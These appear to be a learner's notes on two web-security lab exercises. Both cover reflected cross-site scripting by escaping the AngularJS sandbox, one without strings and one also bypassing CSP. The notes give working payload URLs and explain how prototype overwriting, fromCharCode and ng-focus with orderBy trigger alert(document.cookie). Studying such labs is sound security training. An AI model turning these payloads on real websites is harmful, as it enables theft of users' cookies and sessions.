## Lab: Reflected XSS with AngularJS sandbox escape without strings
Search bar
```
https://YOUR-LAB-ID.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```
Where:
```JS
toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
// equals to
x=alert(1)
```
And:
```
toString().constructor.prototype.charAt=[].join
```
Overwrites `toString().constructor.prototype.charAt` method to be the array join method `[].join` so now, `anyString.charAt(...)` behaves like `Array.prototype.join`.

This will allow AngularJS to execute `alert(1)` since:
``` JS
toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
// Is a call to:
Function.fromCharCode(120,61,97,108,101,114,116,40,49,41)
// So the function becomes
x=alert(1)
```

General Payload Structure
```JS
?param=VALUE1;EXPR1;[1]|orderBy:EXPR2=1
```
Where:
- `VALUE1` ensures the request is accepted
- `EXPR1` modifies prototype / setting up context
- `EXPR2` is decoded into malicious JavaScript


## Lab: Reflected XSS with AngularJS sandbox escape and CSP
Perform a cross-site scripting attack that bypasses CSP, escapes the AngularJS sandbox, and alerts `document.cookie`.
### Attack:
```HTML
<script>
location='https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
</script>
```
URL-decoded becomes:
```HTML
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
```
AngularJS evaludates the expression inside `ng-focus` to trigger:
```JS
alert(document.cookie)
```

Basically, `<input id=x ng-focus=...>` creates an input field with an onFocus function that evaluates:
```JS
$event.composedPath() | orderBy: '(z=alert)(document.cookie)'
```

The `#x` at the end of the URL, makes the browser scroll to element with `id="x"` making the browser to focus on the field and triggering `ng-focus`

### Vulnerability
AngularJS expression `'(z=alert)(document.cookie)'` allows to evaluate it while sorting. 